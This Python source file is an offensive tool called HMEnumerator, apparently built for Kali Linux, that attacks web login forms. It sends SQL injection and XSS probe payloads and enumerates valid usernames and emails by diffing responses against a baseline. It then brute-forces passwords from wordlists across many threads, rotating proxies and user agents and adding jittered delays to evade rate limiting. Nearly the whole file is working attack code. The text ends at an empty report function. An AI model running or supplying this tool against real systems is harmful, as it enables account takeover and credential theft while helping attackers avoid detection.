#!/usr/bin/env python3

import requests
import sys
import re
import os
import logging
import json
from time import sleep, time
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup
from urllib.parse import urlparse, urljoin
from datetime import datetime, timezone
from html import escape
import random
import threading # For Lock

# --- 1. Configuration Class ---
class HMConfig:
    """Holds configuration for HMEnumerator."""
    def __init__(self, target_url, max_threads=10, suppress_csrf_warning=False,
                 username_field_name=None, password_field_name=None,
                 log_dir='logs', report_dir='reports',
                 proxy_list=None, initial_delay=0.5, max_delay=60, jitter=0.5):
        self.target_url = target_url
        self.max_threads = max_threads
        self.suppress_csrf_warning = suppress_csrf_warning
        self.username_field_name = username_field_name
        self.password_field_name = password_field_name
        self.log_dir = log_dir
        self.report_dir = report_dir
        self.proxy_list = proxy_list if proxy_list else []
        self.initial_delay = initial_delay
        self.max_delay = max_delay
        self.jitter = jitter
        # Headers for rotation
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.2 Safari/605.1.15',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:90.0) Gecko/20100101 Firefox/90.0'
        ]

# Color codes for Kali Linux terminal
class Colors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    PURPLE = '\033[0;35m'
    CYAN = '\033[0;36m'
    RED = '\033[0;31m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    BLUE = '\033[0;34m'

# ASCII Art with colors
BANNER = f"""
{Colors.RED}██╗░░██╗███╗░░░███╗███████╗███╗░░██╗
{Colors.RED}██║░░██║████╗░████║██╔════╝████╗░██║
{Colors.YELLOW}███████║██╔████╔██║█████╗░░██╔██╗██║
{Colors.YELLOW}██╔══██║██║╚██╔╝██║██╔══╝░░██║╚████║
{Colors.GREEN}██║░░██║██║░╚═╝░██║███████╗██║░╚███║
{Colors.GREEN}╚═╝░░╚═╝╚═╝░░░░░╚═╝  ╚══════╝╚═╝░░╚══╝
"""

def colored_timestamp():
    """Return a timezone-aware UTC timestamp string colored cyan (with milliseconds)."""
    now = datetime.now(timezone.utc)
    ms = int(now.microsecond / 1000)
    ts = now.strftime('%Y-%m-%d %H:%M:%S') + f",{ms:03d}"
    return f"{Colors.CYAN}{ts}{Colors.ENDC}"

class HMEnumerator:
    def __init__(self, config: HMConfig):
        self.config = config
        self.session = requests.Session()
        self.base_headers = {
            'User-Agent': random.choice(self.config.user_agents),
            'Content-Type': 'application/x-www-form-urlencoded',
        }
        self.target_url = config.target_url
        self.base_url = self.get_base_url(config.target_url)
        self.delay = config.initial_delay
        self.csrf_token_name = None
        self.csrf_token_value = None
        self.proxy_index = 0
        self.proxy_lock = threading.Lock() # Lock for rotating proxies/delay/etc

        self.vulnerabilities = {
            'SQLi': False,
            'XSS': False,
            'Username_Enumeration': False,
            'Email_Enumeration': False
        }

        # Baseline storage for Diff-Based Enumeration
        self.baseline_fingerprint = None # Tuple: (status_code, content_length)
        self.baseline_body = None  # Full body for detailed diff

        try:
            path = urlparse(self.target_url).path or ""
            if path.lower().endswith('.php'):
                self.vulnerabilities['Username_Enumeration'] = True
                self.vulnerabilities['Email_Enumeration'] = True
        except Exception:
            pass

        # Results collected for reporting
        self.valid_usernames = []
        self.valid_emails = []
        self.credentials_found = []
        self.scan_start_time = None
        self.scan_end_time = None

        # Logging setup using config
        os.makedirs(self.config.log_dir, exist_ok=True)
        os.makedirs(self.config.report_dir, exist_ok=True)
        timestamp = datetime.now(timezone.utc).strftime('%Y%m%dT%H%M%SZ')
        log_file = os.path.join(self.config.log_dir, f'HM_Log_{timestamp}.log')
        self.logger = logging.getLogger(f'HMEnumerator_{timestamp}')
        self.logger.setLevel(logging.DEBUG)

        # Standard log setup (unchanged)
        fh = logging.FileHandler(log_file)
        fh.setLevel(logging.DEBUG)
        ch = logging.StreamHandler()
        ch.setLevel(logging.INFO)
        formatter = logging.Formatter('%(asctime)s - %(levelname)s - %(message)s')
        fh.setFormatter(formatter)
        ch.setFormatter(formatter)
        if not self.logger.handlers:
            self.logger.addHandler(fh)
            self.logger.addHandler(ch)

        self.logger.info('Logger initialized')
        
    def get_configured_proxy(self):
        """Rotates and returns the currently configured proxy dict."""
        if not self.config.proxy_list:
            return None
        
        with self.proxy_lock:
            proxy_url = self.config.proxy_list[self.proxy_index]
            self.proxy_index = (self.proxy_index + 1) % len(self.config.proxy_list)
            
        proxies = {
            "http": proxy_url,
            "https": proxy_url,
        }
        return proxies

    def get_base_url(self, url):
        """Extract base URL from the target URL"""
        parsed = urlparse(url)
        return f"{parsed.scheme}://{parsed.netloc}"

    def print_status(self, message, status="info"):
        """Print colored status messages and log them. Prefix with colored timestamp."""
        ts = colored_timestamp()
        if status == "info":
            print(f"{ts} {Colors.BLUE}[*]{Colors.ENDC} {message}")
            self.logger.info(message)
        elif status == "success":
            if 'invalid password' in message.lower() or 'valid username found' in message.lower() or 'valid email found' in message.lower(): 
                print(f"{ts} {Colors.GREEN}[+]{Colors.ENDC} {Colors.GREEN}{Colors.BOLD}{message}{Colors.ENDC}")
                self.logger.info(message)
            else:
                print(f"{ts} {Colors.GREEN}[+]{Colors.ENDC} {message}")
                self.logger.info(message)
        elif status == "warning":
            print(f"{ts} {Colors.YELLOW}[!]{Colors.ENDC} {message}")
            self.logger.warning(message)
        elif status == "error":
            def replace_phrase(text):
                pattern_username = re.compile(re.escape('Username does not exist'), re.IGNORECASE)
                pattern_email = re.compile(re.escape('Email does not exist'), re.IGNORECASE)
                text = pattern_username.sub(f"{Colors.RED}{Colors.BOLD}Username does not exist{Colors.ENDC}", text)
                text = pattern_email.sub(f"{Colors.RED}{Colors.BOLD}Email does not exist{Colors.ENDC}", text)
                return text

            colored_msg = replace_phrase(message)
            print(f"{ts} {Colors.RED}[-]{Colors.ENDC} {colored_msg}")
            self.logger.error(message)
        elif status == "important":
            print(f"{ts} {Colors.PURPLE}[!]{Colors.BOLD}{message}{Colors.ENDC}")
            self.logger.critical(message)

    def make_request(self, method, url, **kwargs):
        """
        Handles requests with rotation, jittered delay, and rate-limit detection.
        Returns the response object or None on critical failure.
        """
        # 1. Apply Jittered Delay
        with self.proxy_lock:
            sleep_time = self.delay + random.uniform(0, self.config.jitter)
            sleep(sleep_time)

        # 2. Rotate User-Agent & Proxy
        headers = self.base_headers.copy()
        headers['User-Agent'] = random.choice(self.config.user_agents)
        proxies = self.get_configured_proxy()
        
        # Merge provided headers with base headers, prioritizing kwargs
        if 'headers' in kwargs:
            headers.update(kwargs.pop('headers'))

        try:
            # Set a more aggressive timeout for professional testing
            if 'timeout' not in kwargs:
                 kwargs['timeout'] = 15 
            
            response = self.session.request(
                method, 
                url, 
                headers=headers, 
                proxies=proxies, 
                **kwargs
            )

            # 3. Rate-Limit Detection and Backoff
            if response.status_code == 429 or response.elapsed.total_seconds() > 5:
                # Use proxy_lock to ensure only one thread modifies the delay at a time
                with self.proxy_lock:
                    self.print_status("Rate limit detected (429 or slow response). Increasing delay.", "warning")
                    self.delay = min(self.delay * 1.5, self.config.max_delay) # Increase delay by 50%
                    self.print_status(f"New delay is now: {round(self.delay, 2)} seconds.", "warning")
            
            # 4. Check for Captcha/Lockout (based on HTML content)
            if "captcha" in response.text.lower() or "account locked" in response.text.lower():
                self.print_status("Captcha or account lockout page detected. Consider stopping.", "important")
                
            return response

        except requests.exceptions.Timeout:
            self.print_status("Request timed out.", "error")
            return None
        except requests.RequestException as e:
            self.logger.error(f"Request failed: {e}")
            return None


    def get_baseline_response(self):
        """Sends a request with a known non-existent user to establish a negative baseline."""
        if self.baseline_fingerprint:
            return True # Already established

        self.print_status("Establishing negative baseline response for enumeration comparison...", "info")
        
        # Try to find field names first (must be done before the request)
        self.retrieve_form_details()
        
        # Use known invalid credentials
        test_user = "nonexistent_user1234567890" 
        test_pass = "notarealpassword1234567890" 
        
        # Prefer the user-defined/detected fields
        user_field = self.config.username_field_name or self.config.password_field_name or 'username'
        pass_field = self.config.password_field_name or 'password'
        
        data = {
            user_field: test_user,
            pass_field: test_pass
        }

        # Add CSRF token if available
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value
        
        try:
            response = self.make_request(
                'POST',
                self.target_url,
                data=data,
                allow_redirects=False,
                timeout=10 # Higher timeout for this critical setup request
            )

            if response and response.status_code not in (500, 502, 503):
                self.baseline_fingerprint = (response.status_code, len(response.content))
                self.baseline_body = response.text
                self.print_status(f"Baseline established: Status={response.status_code}, Length={len(response.content)} bytes.", "success")
                return True
            else:
                self.print_status(f"Failed to establish baseline response. Server error: {response.status_code}", "error")
                return False

        except Exception as e:
            self.print_status(f"Critical error establishing baseline: {str(e)}", "error")
            return False

    def retrieve_form_details(self):
        """Helper to call get_csrf_token which also finds form fields."""
        try:
            response = self.session.get(self.target_url, headers=self.base_headers, timeout=5)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')

            if not form:
                return

            # Check for CSRF token (this also detects field name)
            self.get_csrf_token()

            # Attempt to autodetect fields if not already set by user
            if not self.config.username_field_name or not self.config.password_field_name:
                inputs = form.find_all('input')
                for input_tag in inputs:
                    name = input_tag.get('name', '')
                    lname = name.lower()
                    
                    if not self.config.username_field_name and ('user' in lname or 'login' in lname or 'email' in lname or 'name' in lname):
                        self.config.username_field_name = name
                        
                    if not self.config.password_field_name and ('pass' in lname or 'pwd' in lname):
                         self.config.password_field_name = name
                
                # If still not found, set defaults
                if not self.config.username_field_name:
                    self.config.username_field_name = 'username'
                if not self.config.password_field_name:
                    self.config.password_field_name = 'password'


        except Exception as e:
            self.print_status(f"Error retrieving form details: {str(e)}", "error")
            pass

    def scan_vulnerabilities(self):
        """Scan the target for common vulnerabilities"""
        self.print_status("Starting vulnerability scan...", "info")

        # Ensure we have form details before scanning
        self.retrieve_form_details()
        self.get_baseline_response() # Also runs here to prepare for enum test

        # Check for SQL Injection
        self.test_sqli()

        # Check for XSS
        self.test_xss()

        # Check for Username/Email Enumeration 
        self.test_enumeration()

        # Print scan results
        self.print_vulnerability_report()

    def test_sqli(self):
        """Test for SQL Injection vulnerabilities - updated to use make_request."""
        test_payloads = [
            "'", "\"", "' OR '1'='1", '\" OR \"1\"=\"1',
            "' OR 1=1--", "admin'--", "1' ORDER BY 1--",
        ]

        try:
            # Get form action URL
            response = self.session.get(self.target_url, headers=self.base_headers, timeout=7)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')

            if not form:
                self.print_status("No form found for SQLi testing", "warning")
                return

            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            # Find input fields
            inputs = form.find_all('input')
            data_fields = {}
            for input_tag in inputs:
                name = input_tag.get('name')
                if name and name.lower() not in ['submit', 'csrf_token', '_token']:
                    data_fields[name] = "testdata"

            if not data_fields:
                self.print_status("No suitable input fields found for SQLi testing", "warning")
                return

            # Test each payload
            for payload in test_payloads:
                test_data = data_fields.copy()
                for field in test_data:
                    test_data[field] = payload

                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value

                try:
                    response = self.make_request(
                        'POST',
                        form_action,
                        data=test_data,
                        timeout=7
                    )
                    
                    if not response: continue

                    errors = [
                        "SQL syntax", "MySQL server", "ORA-00933",
                        "syntax error", "unclosed quotation mark", "SQL command not properly ended"
                    ]

                    if any(error.lower() in response.text.lower() for error in errors):
                        self.vulnerabilities['SQLi'] = True
                        self.print_status(f"Potential SQL Injection vulnerability found with payload: {payload}", "success")
                        return

                except Exception as e:
                    self.logger.debug(f"SQLi test request failed for payload {payload}: {e}")
                    continue

        except Exception as e:
            self.print_status(f"Error during SQLi testing: {str(e)}", "error")

    def test_xss(self):
        """Test for XSS vulnerabilities - updated to use make_request."""
        test_payloads = [
            "<script>alert('XSS')</script>",
            '\">\"<script>alert(\'XSS\')</script>',
            "'><script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg/onload=alert('XSS')>"
        ]

        try:
            # Get form action URL
            response = self.session.get(self.target_url, headers=self.base_headers, timeout=7)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')
            
            if not form: return

            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            inputs = form.find_all('input')
            data_fields = {}
            for input_tag in inputs:
                name = input_tag.get('name')
                if name and name.lower() not in ['submit', 'csrf_token', '_token']:
                    data_fields[name] = "testdata"

            # Test each payload
            for payload in test_payloads:
                test_data = data_fields.copy()
                for field in test_data:
                    test_data[field] = payload

                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value

                try:
                    response = self.make_request(
                        'POST',
                        form_action,
                        data=test_data,
                        timeout=7
                    )
                    
                    if not response: continue

                    if payload in response.text:
                        self.vulnerabilities['XSS'] = True
                        self.print_status(f"Potential XSS vulnerability found with payload: {payload}", "success")
                        return

                except Exception as e:
                    self.logger.debug(f"XSS test request failed for payload {payload}: {e}")
                    continue

        except Exception as e:
            self.print_status(f"Error during XSS testing: {str(e)}", "error")

    def test_enumeration(self):
        """Test for username/email enumeration vulnerabilities using the baseline technique."""
        if not self.baseline_fingerprint:
            self.print_status("Baseline not established, skipping enumeration vulnerability test.", "warning")
            return

        test_users = ["test", "administrator", "admin", "user"]
        test_emails = ["admin@example.com", "test@example.com", "user@example.com"]
        
        # Use user-specified field names or auto-detected ones (from retrieve_form_details)
        user_field = self.config.username_field_name
        pass_field = self.config.password_field_name

        if not user_field or not pass_field:
            self.print_status("Could not determine crucial form fields for enumeration testing.", "warning")
            return

        def check_for_diff(identifier, is_email=False):
            """Generic check to see if an identifier yields a different response than the baseline."""
            
            data = {
                (user_field if not is_email else 'email_field_placeholder'): identifier, # Placeholder as field name might be the same
                pass_field: "invalid_password_for_check_hm"
            }
            
            # If the user has a separate email field name, use it. Otherwise, use the general user one.
            if is_email and 'email' in user_field.lower():
                data = {user_field: identifier, pass_field: "invalid_password_for_check_hm"}
            elif not is_email and 'user' in user_field.lower():
                 data = {user_field: identifier, pass_field: "invalid_password_for_check_hm"}
            
            if self.csrf_token_name and self.csrf_token_value:
                data[self.csrf_token_name] = self.csrf_token_value

            try:
                response = self.make_request(
                    'POST',
                    self.target_url,
                    data=data,
                    allow_redirects=False,
                    timeout=7
                )
                
                if not response: return False
                
                current_fingerprint = (response.status_code, len(response.content))
                
                # Critical check: Does the response differ from the non-existent user?
                if current_fingerprint != self.baseline_fingerprint:
                    return True # Enumeration revealed a difference!
                
                # Secondary check: Look for "invalid password" type messages 
                # that would not be present if the account didn't exist.
                if re.search(r'wrong|invalid|incorrect.*pass', response.text, re.IGNORECASE):
                    # We must be extremely sure this message wasn't in the baseline response
                    if not re.search(r'wrong|invalid|incorrect.*pass', self.baseline_body, re.IGNORECASE):
                         return True

            except Exception as e:
                self.logger.debug(f"Enumeration test failed for {identifier}: {e}")
            return False

        # --- Test Username Enumeration ---
        if 'user' in user_field.lower() or 'username' in user_field.lower():
            for user in test_users:
                if check_for_diff(user, is_email=False):
                    self.vulnerabilities['Username_Enumeration'] = True
                    self.print_status("Potential Username Enumeration vulnerability found", "success")
                    break
        
        # --- Test Email Enumeration ---
        if 'email' in user_field.lower() or 'mail' in user_field.lower():
            for email in test_emails:
                if check_for_diff(email, is_email=True):
                    self.vulnerabilities['Email_Enumeration'] = True
                    self.print_status("Potential Email Enumeration vulnerability found", "success")
                    break

    def print_vulnerability_report(self):
        """Print a summary of found vulnerabilities - logic remains the same"""
        self.print_status("Vulnerability Scan Results:", "info")
        print(f"\n{Colors.BOLD}{'Vulnerability':<25}{'Status':<15}{Colors.ENDC}")
        print("-" * 40)

        for vuln, status in self.vulnerabilities.items():
            if status:
                status_str = f"{Colors.RED}Vulnerable{Colors.ENDC}"
            else:
                status_str = f"{Colors.GREEN}Not Vulnerable{Colors.ENDC}"
            print(f"{vuln:<25}{status_str:<15}")

        print("\n")

    def get_csrf_token(self):
        """Extract CSRF token from the login form - also updates session field names."""
        try:
            response = self.make_request('GET', self.target_url, allow_redirects=True, timeout=7)
            if not response: return False
            soup = BeautifulSoup(response.text, 'html.parser')

            csrf_input = soup.find('input', {'name': 'csrf_token'}) or \
                         soup.find('input', {'name': '_token'}) or \
                         soup.find('input', {'name': 'authenticity_token'}) or \
                         soup.find('input', {'name': 'csrfmiddlewaretoken'}) or \
                         soup.find('input', {'name': 'token'})

            if csrf_input:
                self.csrf_token_name = csrf_input.get('name')
                self.csrf_token_value = csrf_input.get('value')
                self.logger.debug(f"CSRF token found: {self.csrf_token_name}={self.csrf_token_value}")
                return True
            return False
        except Exception as e:
            self.print_status(f"Error getting CSRF token: {str(e)}", "error")
            return False
        
    def _create_data_payload(self, account_identifier, password, field_type='username'):
        """Helper to dynamically create the POST data payload."""
        data = {}
        pass_field = self.config.password_field_name or 'password'
        
        # Decide which field name to use
        # If user provided a specific username/email field, use it. Otherwise, use the generic one.
        user_field = self.config.username_field_name or 'username'
        
        # For simplicity, if we have a single user_field, always use it.
        # If the user is sophisticated, they will set self.config.username_field_name correctly.
        data[user_field] = account_identifier
        data[pass_field] = password
        
        # Add CSRF token if available
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value
            
        return data


    def check_username(self, username, test_password="password123"):
        """Check if a username exists in the system using the baseline technique."""
        if not self.baseline_fingerprint:
            # Fallback to old check if baseline failed
            return self._fallback_check(username, test_password) 
            
        self.get_csrf_token() # Refresh token

        data = self._create_data_payload(username, test_password, field_type='username')

        try:
            response = self.make_request(
                'POST',
                self.target_url,
                data=data,
                allow_redirects=False,
            )
            
            if not response: return {'status': 'error', 'message': 'Request failed or timed out'}

            # Fingerprint check
            current_fingerprint = (response.status_code, len(response.content))
            
            if current_fingerprint != self.baseline_fingerprint:
                diff_msg = f"Diff: Status/Length ({current_fingerprint[0]}/{current_fingerprint[1]} vs {self.baseline_fingerprint[0]}/{self.baseline_fingerprint[1]})"
                return {'status': 'valid', 'message': f'Username exists ({diff_msg})'}
            
            # Secondary check: success redirect
            if response.status_code == 302:
                return {'status': 'valid', 'message': 'Username exists (login redirect)'}

            # Tertiary check: "invalid password" on a valid user
            if re.search(r'wrong|invalid|incorrect.*pass', response.text, re.IGNORECASE) and not re.search(r'wrong|invalid|incorrect.*pass', self.baseline_body, re.IGNORECASE):
                 return {'status': 'valid', 'message': 'Username exists (invalid password message)'}

            # Default: assumed invalid if no difference was found
            return {'status': 'invalid', 'message': 'Username does not exist (Response matched baseline)'}

        except Exception as e:
            self.logger.debug(f"check_username error for {username}: {e}")
            return {'status': 'error', 'message': str(e)}

    def check_email(self, email, test_password="password123"):
        """Check if an email exists in the system using the baseline technique."""
        if not self.baseline_fingerprint:
            # Fallback to old check if baseline failed
            return self._fallback_check(email, test_password)

        self.get_csrf_token() # Refresh token

        data = self._create_data_payload(email, test_password, field_type='email')

        try:
            response = self.make_request(
                'POST',
                self.target_url,
                data=data,
                allow_redirects=False,
            )
            
            if not response: return {'status': 'error', 'message': 'Request failed or timed out'}
            
            # Fingerprint check
            current_fingerprint = (response.status_code, len(response.content))
            
            if current_fingerprint != self.baseline_fingerprint:
                diff_msg = f"Diff: Status/Length ({current_fingerprint[0]}/{current_fingerprint[1]} vs {self.baseline_fingerprint[0]}/{self.baseline_fingerprint[1]})"
                return {'status': 'valid', 'message': f'Email exists ({diff_msg})'}
            
            # Secondary check: success redirect
            if response.status_code == 302:
                return {'status': 'valid', 'message': 'Email exists (login redirect)'}
            
            # Tertiary check: "invalid password" on a valid user
            if re.search(r'wrong|invalid|incorrect.*pass', response.text, re.IGNORECASE) and not re.search(r'wrong|invalid|incorrect.*pass', self.baseline_body, re.IGNORECASE):
                 return {'status': 'valid', 'message': 'Email exists (invalid password message)'}

            # Default: assumed invalid if no difference was found
            return {'status': 'invalid', 'message': 'Email does not exist (Response matched baseline)'}

        except Exception as e:
            self.logger.debug(f"check_email error for {email}: {e}")
            return {'status': 'error', 'message': str(e)}

    # Fallback function (retains old logic for simple string checks)
    def _fallback_check(self, account_identifier, test_password):
        """Fall back to basic string/status code checks if baseline fails."""
        self.print_status("Running basic enumeration check (baseline not available).", "warning")
        self.get_csrf_token()
        data = self._create_data_payload(account_identifier, test_password)
        
        try:
            response = self.make_request(
                'POST', self.target_url, data=data, allow_redirects=False
            )
            
            if not response: return {'status': 'error', 'message': 'Request failed or timed out'}

            # Basic checks
            if response.status_code == 302:
                return {'status': 'valid', 'message': 'Account exists (login redirect)'}
            elif "Wrong credentials" in response.text or "wrong credentials" in response.text.lower():
                return {'status': 'valid', 'message': 'Account exists (invalid password)'}
            elif "does not exist" in response.text.lower() or "not found" in response.text.lower():
                 return {'status': 'invalid', 'message': 'Account does not exist'}
            
            return {'status': 'unknown', 'message': 'Unknown response (fallback check)'}
            
        except Exception as e:
            return {'status': 'error', 'message': str(e)}

    def check_password(self, account_identifier, password):
        """Check if a password is valid for a given account (username or email)."""
        self.get_csrf_token() # Refresh token

        # Determine if we are checking a username or email based on the input string format
        is_email = "@" in account_identifier
        field_type = 'email' if is_email else 'username'

        data = self._create_data_payload(account_identifier, password, field_type)
        
        try:
            response = self.make_request(
                'POST',
                self.target_url,
                data=data,
                allow_redirects=False,
            )

            if not response:
                return {'status': 'error', 'message': 'Request failed', 'account_id': account_identifier, 'password': password}

            self.logger.debug(f"check_password response ({account_identifier}) status: {response.status_code}")
            
            if response.status_code == 302:
                # Success
                return {'status': 'valid', 'message': 'Valid credentials', 'account_id': account_identifier, 'password': password}
            elif "Wrong credentials" in response.text or "wrong credentials" in response.text.lower():
                # Invalid password for existing account
                return {'status': 'invalid', 'message': 'Invalid password', 'account_id': account_identifier, 'password': password}
            
            # The account ID might be invalid or a CAPTCHA appeared etc.
            return {'status': 'unknown', 'message': 'Unknown response', 'account_id': account_identifier, 'password': password}

        except Exception as e:
            self.logger.debug(f"check_password error for {account_identifier}:{password}: {e}")
            return {'status': 'error', 'message': str(e), 'account_id': account_identifier, 'password': password}

    def enumerate_credentials(self, email_file, password_file, username_file=None):
        """
        Main function for Mode 1:
        Handles vulnerability scan, username/email enumeration, and password testing for discovered accounts.
        """
        self.scan_start_time = time()
        self.print_status("Starting Mode 1: Scan, Enumerate, and Brute-force Valid Accounts...", "info")
        
        # 1. Vulnerability Scan (includes get_baseline_response)
        self.scan_vulnerabilities()

        # 2. Username Enumeration (if file provided)
        if username_file and os.path.exists(username_file) and self.vulnerabilities['Username_Enumeration']:
            self.print_status("Starting username enumeration phase...", "info")
            try:
                with open(username_file, 'r') as f:
                    usernames = [line.strip() for line in f if line.strip()]
            except FileNotFoundError:
                self.print_status(f"Username file '{username_file}' not found", "error")
                usernames = []
            
            if self.baseline_fingerprint: # Only run on baseline stability
                for username in usernames:
                    result = self.check_username(username)
                    if result['status'] == 'valid':
                        self.print_status(f"Valid username found: {username} - {result.get('message', 'Enumeration difference detected')}", "success")
                        self.valid_usernames.append({'account_id': username, 'message': result.get('message', 'Enum diff')})
                    elif result['status'] == 'invalid':
                        self.print_status(f"Invalid username: {username} - {result['message']}", "error")
        elif username_file and not self.vulnerabilities['Username_Enumeration']:
             self.print_status("Username enumeration skipped: Target does not appear vulnerable to enumeration based on scan.", "warning")

        # 3. Email Enumeration (if file provided)
        if email_file and os.path.exists(email_file) and self.vulnerabilities['Email_Enumeration']:
            self.print_status("Starting email enumeration phase...", "info")
            try:
                with open(email_file, 'r') as f:
                    emails = [line.strip() for line in f if line.strip()]
            except FileNotFoundError:
                self.print_status(f"Email file '{email_file}' not found", "error")
                emails = []

            if self.baseline_fingerprint: # Only run on baseline stability
                for email in emails:
                    result = self.check_email(email)
                    if result['status'] == 'valid':
                        self.print_status(f"Valid email found: {email} - {result.get('message', 'Enumeration difference detected')}", "success")
                        self.valid_emails.append({'account_id': email, 'message': result.get('message', 'Enum diff')})
                    elif result['status'] == 'invalid':
                        self.print_status(f"Invalid email: {email} - {result['message']}", "error")
        elif email_file and not self.vulnerabilities['Email_Enumeration']:
             self.print_status("Email enumeration skipped: Target does not appear vulnerable to enumeration based on scan.", "warning")
        
        # 4. Consolidate and Brute-force
        valid_accounts = self.valid_usernames + self.valid_emails

        if not valid_accounts:
            account_type = ("usernames and emails" if username_file and email_file else 
                            "usernames" if username_file else 
                            "emails" if email_file else "accounts processed")
            self.print_status(f"No valid {account_type} found. Exiting enumeration phase.", "warning")
            self.scan_end_time = time()
            self.generate_html_report()
            return
        
        self.print_status(f"{Colors.GREEN}-{Colors.ENDC}{Colors.BOLD}Found {len(valid_accounts)} valid account(s):", "success")
        for item in valid_accounts:
            ts = colored_timestamp()
            print(f"{ts} {Colors.CYAN}-{Colors.ENDC} {Colors.GREEN}{item['account_id']}{Colors.ENDC}")

        proceed = input(f"\n{Colors.YELLOW}[?]{Colors.ENDC} Proceed with password brute-forcing for these valid accounts? (Y/n): ").strip().lower()
        if proceed not in ('', 'y', 'yes'):
            self.print_status("Operation cancelled by user.", "warning")
            self.scan_end_time = time()
            self.generate_html_report()
            return

        self.print_status("Starting password brute-forcing phase...", "info")
        try:
            with open(password_file, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Password file '{password_file}' not found", "error")
            return

        # Prepare all password checks to run in a single large thread pool
        tasks = []
        for account in valid_accounts:
            account_id = account['account_id']
            for password in passwords:
                tasks.append((account_id, password))
        
        found_accounts = set()
        
        self.print_status(f"Running {len(tasks)} total attempts across {len(valid_accounts)} accounts...", "info")
        
        with ThreadPoolExecutor(max_workers=self.config.max_threads) as executor:
            # Map all check_password calls to the executor
            futures = {executor.submit(self.check_password, account_id, password): (account_id, password) for account_id, password in tasks}
            
            for future in as_completed(futures):
                result = future.result()
                account_id, tested_password = futures[future]
                
                # If we've already found a cred for this account, skip further logging for it
                if account_id in found_accounts:
                    continue

                if result['status'] == 'valid':
                    self.print_status(f"CREDENTIALS FOUND: {result['account_id']}:{result['password']}", "important")
                    self.credentials_found.append({'account_id': result['account_id'], 'password': result['password']})
                    found_accounts.add(account_id)
                    # Once found, cancel all other tasks for this specific account
                    for f in futures:
                        if f._state == 'RUNNING' and futures[f][0] == account_id:
                            f.cancel()
                    continue 
                elif result['status'] == 'invalid':
                    ts = colored_timestamp()
                    print(f"\r{ts} {Colors.RED}[-]{Colors.ENDC} Testing: {account_id}:{tested_password.ljust(20)}", end='', flush=True)

        print("\r" + " " * 80, end='\r') # Clear the testing line

        self.scan_end_time = time()
        self.print_results(self.credentials_found)
        self.generate_html_report()

    def brute_force_all(self, password_file, email_file=None, username_file=None):
        """
        Brute-force mode (Mode 2): attempt all combinations from all loaded account files x password_file.
        """
        self.scan_start_time = time()
        self.print_status("Starting Mode 2: Brute-force (all combos) mode...", "info")

        # Important: Get form details and baseline even in brute-force mode for better `check_password`
        self.retrieve_form_details()
        self.get_csrf_token()

        accounts_to_test = []

        if username_file and os.path.exists(username_file):
            try:
                with open(username_file, 'r') as f:
                    usernames = [line.strip() for line in f if line.strip()]
                    accounts_to_test.extend(usernames)
            except FileNotFoundError:
                self.print_status(f"Username file '{username_file}' not found", "error")

        if email_file and os.path.exists(email_file):
            try:
                with open(email_file, 'r') as f:
                    emails = [line.strip() for line in f if line.strip()]
                    accounts_to_test.extend(emails)
            except FileNotFoundError:
                self.print_status(f"Email file '{email_file}' not found", "error")

        try:
            with open(password_file, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Password file '{password_file}' not found", "error")
            return

        if not accounts_to_test or not passwords:
            self.print_status("Account list(s) or password list is empty.", "error")
            return

        tasks = []
        for account_id in accounts_to_test:
            for password in passwords:
                tasks.append((account_id, password))

        self.print_status(f"Loaded {len(accounts_to_test)} accounts and {len(passwords)} passwords. Running {len(tasks)} total combinations...", "info")
        
        found_accounts = set()
        
        with ThreadPoolExecutor(max_workers=self.config.max_threads) as executor:
            futures = {executor.submit(self.check_password, account_id, password): (account_id, password) for account_id, password in tasks}

            for future in as_completed(futures):
                result = future.result()
                account_id, tested_password = futures[future]

                if account_id in found_accounts:
                    continue

                if result['status'] == 'valid':
                    self.print_status(f"CREDENTIALS FOUND: {result['account_id']}:{result['password']}", "important")
                    self.credentials_found.append({'account_id': result['account_id'], 'password': result['password']})
                    found_accounts.add(account_id)
                    # Cancel other futures for the found account
                    for f in futures:
                        if f._state == 'RUNNING' and futures[f][0] == account_id:
                            f.cancel()
                elif result['status'] == 'invalid':
                    ts = colored_timestamp()
                    print(f"\r{ts} {Colors.RED}[-]{Colors.ENDC} Testing: {account_id}:{tested_password.ljust(20)}", end='', flush=True)

        print("\r" + " " * 80, end='\r') # Clear the testing line
        
        self.scan_end_time = time()
        self.print_results(self.credentials_found)
        self.generate_html_report()

    def print_results(self, credentials):
        """Print final results summary."""
        if credentials:
            self.print_status("Successful logins found:", "success")
            for cred in credentials:
                ts = colored_timestamp()
                print(f"{ts} {Colors.GREEN}-{Colors.BOLD} {cred['account_id']}:{Colors.GREEN}{Colors.BOLD}{cred['password']}{Colors.ENDC}")
        else:
            self.print_status("No valid credentials found", "error")

    def generate_html_report(self):
